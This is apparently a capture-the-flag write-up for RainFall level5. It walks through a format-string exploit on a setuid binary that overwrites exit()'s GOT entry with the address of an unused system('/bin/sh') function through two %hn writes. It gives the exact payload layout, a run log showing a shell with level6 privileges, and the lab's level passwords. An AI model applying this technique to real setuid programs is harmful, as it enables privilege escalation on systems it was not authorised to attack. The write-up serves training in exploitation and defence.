# level5

| | |
| --- | --- |
| login | `level5` / `0f99ba5e9c446258a69b290407a6c60859e9c2d25b26575cafc9ae6d75e9456a` (level4's flag) |
| next pass (level6) | `d3b7bf1025225bd715fa8ccb54ef06ca70b9125ac855aeab4878217177f41a31` |

Setuid binary owned by level6, same format-string tell as before (`%x` leaks the stack). But
this time there's no `m == magic` gate to satisfy, so where do I aim the `%n`?

`n()` does the usual `printf(buf)`, then calls `exit(1)`. And there's a function nobody calls
(see `source`):

```
080484a4 <o>:
 80484aa:  mov  DWORD PTR [esp],0x80485f0   ; "/bin/sh"
 80484b1:  call system
...
80484f3:  call printf                       ; n() -> printf(buf), the bug
80484ff:  call exit                         ; <- the call I redirect
```

`o()` is a ready-made `system("/bin/sh")` at `0x080484a4`, unreferenced. And right after the
vulnerable `printf`, `n()` calls `exit()`. On a dynamically linked binary `exit()` goes through
its GOT entry, a writable function pointer. Overwrite that pointer with `o()`'s address and the
`exit(1)` call runs `o()` instead.

```
$ objdump -R level5 | grep exit
08049838 R_386_JUMP_SLOT  exit
```

So: write `0x080484a4` into `0x08049838`.

## the two-write trick

`0x080484a4` as a single `%n` would mean printing 134 million characters. Split it into two
2-byte `%hn` writes (each caps the count at 65535):

- low half  -> `0x08049838` gets `0x84a4` (33956)
- high half -> `0x0804983a` gets `0x0804` (2052)

Write the smaller count first. Our buffer starts at arg offset 4 (`AAAA...%4$x` -> `41414141`),
so the two target addresses go in as args 4 and 5:

```
[0x0804983a][0x08049838]  %2044d %4$hn   %31904d %5$hn
 arg4        arg5          -> 2052         -> 33956
 (8 chars)                  high=0x0804    low=0x84a4
```

8 bytes of addresses + 2044 = 2052 for the first `%hn` (writes `0x0804` high), then + 31904 =
33956 for the second (writes `0x84a4` low). Together: `0x080484a4`.

Both counts have to add up to the exact byte. Off by one and `printf` scribbles the wrong pointer
into the GOT, the binary dies, and you get to recount 33956 characters by hand like it's 1987.
Ask me how many times.

```bash
level5@RainFall:~$ (python /tmp/l5_exploit.py; cat) | ./level5
id
uid=2045(level5) ... euid=2064(level6) ...
cat /home/user/level6/.pass
d3b7bf1025225bd715fa8ccb54ef06ca70b9125ac855aeab4878217177f41a31
```

`exit()` never exits, it runs `o()`, which hands over a shell with euid level6.
